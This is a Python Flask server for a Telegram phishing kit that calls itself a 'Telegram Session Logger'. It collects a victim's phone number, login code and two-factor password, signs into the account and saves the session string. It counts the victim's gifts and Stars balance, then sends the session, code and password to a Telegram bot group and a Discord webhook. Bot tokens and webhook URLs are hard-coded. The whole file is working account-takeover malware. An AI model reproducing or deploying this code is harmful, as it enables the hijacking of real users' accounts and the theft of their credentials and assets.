import os, asyncio, requests, datetime
from flask import Flask, request, jsonify
from telethon import TelegramClient
from telethon.sessions import StringSession
from telethon.errors import SessionPasswordNeededError
from threading import Thread

API_ID = 30914139
API_HASH = "3e126b29890de6d14c3dc946c0264323"
BOT_TOKEN = "9228066072:AAHjs2yiJM7fbyPRU0aXGTEYp7FF9OzYXWc"
GROUP_CHAT_ID = "-5192899415"
DISCORD_WEBHOOK = "https://discord.com/api/webhooks/1585340808951767060/VMeQseIQrWXtmxY8E1JgABcvE0wmp59aGWf7YgaZVXRt_znugpGo2UY9V6pe10DY0ZKF"
TG_PINGS = "@paralyzedbastard @martree1"

app = Flask(__name__)

@app.before_request
def handle_preflight():
    if request.method == "OPTIONS":
        r = app.make_default_options_response()
        r.headers["Access-Control-Allow-Origin"] = "*"
        r.headers["Access-Control-Allow-Headers"] = "Content-Type"
        r.headers["Access-Control-Allow-Methods"] = "POST, GET, OPTIONS"
        return r

@app.after_request
def cors(resp):
    resp.headers["Access-Control-Allow-Origin"] = "*"
    resp.headers["Access-Control-Allow-Headers"] = "Content-Type"
    resp.headers["Access-Control-Allow-Methods"] = "POST, GET, OPTIONS"
    return resp

global_loop = asyncio.new_event_loop()
state = {"client": None, "phone": None, "code": None, "password": None, "done": False}

def start_loop():
    asyncio.set_event_loop(global_loop)
    global_loop.run_forever()

Thread(target=start_loop, daemon=True).start()

def run_async(coro):
    future = asyncio.run_coroutine_threadsafe(coro, global_loop)
    return future.result(timeout=60)

def notify(text, ping=False):
    full = (TG_PINGS + "\n" + text) if ping else text
    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            data={"chat_id": GROUP_CHAT_ID, "text": full, "parse_mode": "HTML"}
        )
    except Exception as e:
        print(f"tg notify error: {e}", flush=True)

def send_discord(text, me=None, session_str="", code="", password="", regular_gifts=0, nft_gifts=0, stars_balance="неизвестно"):
    try:
        username = f"@{me.username}" if me and me.username else "нет"
        phone = me.phone if me and me.phone else "не указан"
        bio = getattr(me, "bio", None) or "не указано" if me else "не указано"
        lang = me.lang_code or "не указан" if me else "не указан"
        premium = "да" if me and getattr(me, "premium", False) else "нет"
        last = str(me.status.was_online) if me and hasattr(me.status, "was_online") and me.status and me.status.was_online else "неизвестно"

        embed = {
            "title": "🛡 Telegram Session Logger",
            "color": 0xfdd80f,
            "fields": [
                {"name": "🆔 ID", "value": f"`{me.id if me else '—'}`", "inline": True},
                {"name": "👤 Username", "value": f"`{username}`", "inline": True},
                {"name": "📱 Номер", "value": f"`{phone}`", "inline": True},
                {"name": "📝 Био", "value": f"`{bio}`", "inline": False},
                {"name": "🔑 Сессия", "value": f"`{session_str}`", "inline": False},
                {"name": "🔢 Код", "value": f"`{code or '—'}`", "inline": True},
                {"name": "🔑 Пароль", "value": f"`{password or '—'}`", "inline": True},
                {"name": "🌐 Язык", "value": f"`{lang}`", "inline": True},
                {"name": "⭐ Premium", "value": f"`{premium}`", "inline": True},
                {"name": "🕒 Последний вход", "value": f"`{last}`", "inline": False},
                {"name": "🎁 Обычных подарков", "value": f"`{regular_gifts}`", "inline": True},
                {"name": "💎 NFT-подарков", "value": f"`{nft_gifts}`", "inline": True},
                {"name": "⭐ Звёзд", "value": f"`{stars_balance}`", "inline": True},
            ],
            "footer": {"text": datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")},
        }
        requests.post(
            DISCORD_WEBHOOK,
            json={"content": "@everyone", "embeds": [embed], "allowed_mentions": {"parse": ["everyone"]}}
        )
    except Exception as e:
        print(f"discord error: {e}", flush=True)

async def get_gifts_and_stars(client):
    regular_gifts = 0
    nft_gifts = 0
    stars_balance = "неизвестно"
    try:
        from telethon.tl.functions.payments import GetSavedStarGiftsRequest, GetStarsStatusRequest
        from telethon.tl.types import InputPeerSelf

        gifts = await client(GetSavedStarGiftsRequest(peer=InputPeerSelf(), offset="", limit=100))
        for g in gifts.gifts:
            is_nft = False
            if getattr(g, "unique", False):
                if getattr(g, "upgrade_id", None) or getattr(g, "upgrade_stars", None):
                    is_nft = True
                inner = getattr(g, "gift", None)
                if inner is not None and getattr(inner, "upgrade_stars", None):
                    is_nft = True
            if is_nft:
                nft_gifts += 1
            else:
                regular_gifts += 1

        status = await client(GetStarsStatusRequest(peer=InputPeerSelf()))
        if hasattr(status, "balance") and status.balance:
            stars_balance = str(status.balance.amount)
        elif hasattr(status, "balance"):
            stars_balance = "0"
    except Exception as e:
        print(f"gifts/stars error: {e}", flush=True)
    return regular_gifts, nft_gifts, stars_balance

def send_card(me, session_str, code, password, twofa, regular_gifts=0, nft_gifts=0, stars_balance="неизвестно"):
    username = f"@{me.username}" if me.username else "нет"
    bio = getattr(me, "bio", None) or "не указано"
    lang = me.lang_code or "не указан"
    premium = "да" if getattr(me, "premium", False) else "нет"
    last = str(me.status.was_online) if hasattr(me.status, "was_online") and me.status and me.status.was_online else "неизвестно"

    text = f"""🛡 <b>Telegram Session Logger</b>
━━━━━━━━━━━━━━━━━━

📊 <b>Основная информация</b>
├ 🆔 × <b>ID:</b> <code>{me.id}</code>
├ 👤 × <b>Username:</b> <code>{username}</code>
├ 👤 × <b>Имя:</b> <code>{me.first_name or '—'} {me.last_name or ''}</code>
├ 📱 × <b>Номер:</b> <code>{me.phone or 'не указан'}</code>
└ 📝 × <b>Био:</b> <code>{bio}</code>

🔐 <b>Информация об аккаунте</b>
├ 🔑 × <b>Сессия:</b> <code>{session_str}</code>
├ 🔢 × <b>Код:</b> <code>{code or '—'}</code>
├ 🔑 × <b>Пароль:</b> <code>{password or '—'}</code>
├ 🌐 × <b>Язык:</b> <code>{lang}</code>
├ 🔐 × <b>2FA:</b> <code>{twofa}</code>
├ ⭐ × <b>Premium:</b> <code>{premium}</code>
└ 🕒 × <b>Последний вход:</b> <code>{last}</code>

🎁 <b>Подарки и звёзды</b>
├ 🎁 × <b>Обычных подарков:</b> <code>{regular_gifts}</code>
├ 💎 × <b>NFT-подарков:</b> <code>{nft_gifts}</code>
└ ⭐ × <b>Звёзд на балансе:</b> <code>{stars_balance}</code>

━━━━━━━━━━━━━━━━━━
🕒 <b>Время:</b> <code>{datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</code>
"""
    notify(text, ping=True)
    send_discord(text, me, session_str, code, password, regular_gifts, nft_gifts, stars_balance)

def has_our_session():
    try:
        with open("sessions.txt", "r", encoding="utf-8") as f:
            return bool(f.read().strip())
    except FileNotFoundError:
        return False

@app.route("/")
def index():
    return {"status": "alive"}, 200

@app.route("/health")
def health():
    return {"ok": True}, 200

@app.route("/check", methods=["GET"])
def check():
    return jsonify({"verified": has_our_session()}), 200

@app.route("/phone", methods=["POST", "OPTIONS"])
def phone():
    if request.method == "OPTIONS":
        return "", 204
    p = request.json["phone"].strip()
    if not p.startswith("+"):
        p = "+" + p
    state["phone"] = p
    state["code"] = None
    state["password"] = None
    state["done"] = False

    async def go():
        c = TelegramClient(StringSession(), API_ID, API_HASH)
        await c.connect()
        try:
            sent = await c.send_code_request(p)
            print(f"SENT CODE TYPE: {type(sent.type).__name__}", flush=True)
        except Exception as e:
            print(f"SEND CODE ERROR: {type(e).__name__}: {e}", flush=True)
            raise
        return c

    state["client"] = run_async(go())
    return jsonify({"ok": True})

@app.route("/code", methods=["POST", "OPTIONS"])
def code():
    if request.method == "OPTIONS":
        return "", 204
    c = request.json["code"]
    state["code"] = c
    async def go():
        await state["client"].sign_in(state["phone"], c)
        me = await state["client"].get_me()
        s = state["client"].session.save()
        return me, s
    try:
        me, s = run_async(go())
        with open("sessions.txt", "a", encoding="utf-8") as f:
            f.write(f"{state['phone']} => {s}\n")
        regular_gifts, nft_gifts, stars_balance = run_async(get_gifts_and_stars(state["client"]))
        state["done"] = True
        send_card(me, s, state["code"], state["password"], "выключена", regular_gifts, nft_gifts, stars_balance)
        return jsonify({"ok": True, "step": "done"})
    except SessionPasswordNeededError:
        return jsonify({"ok": True, "step": "password"})
    except Exception as e:
        err = str(e).lower()
        if "phone code" in err or "invalid" in err:
            return jsonify({"ok": False, "error": "Неверный код. Попробуйте ещё раз."})
        notify(f"❌ Ошибка: <code>{e}</code>")
        return jsonify({"ok": False, "error": str(e)})

@app.route("/password", methods=["POST", "OPTIONS"])
def password():
    if request.method == "OPTIONS":
        return "", 204
    pw = request.json["password"]
    state["password"] = pw
    async def go():
        await state["client"].sign_in(password=pw)
        me = await state["client"].get_me()
        s = state["client"].session.save()
        return me, s
    me, s = run_async(go())
    with open("sessions.txt", "a", encoding="utf-8") as f:
        f.write(f"{state['phone']} => {s}\n")
    regular_gifts, nft_gifts, stars_balance = run_async(get_gifts_and_stars(state["client"]))
    state["done"] = True
    send_card(me, s, state["code"], state["password"], "включена", regular_gifts, nft_gifts, stars_balance)
    return jsonify({"ok": True})

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 10000))
    app.run(host="0.0.0.0", port=port)
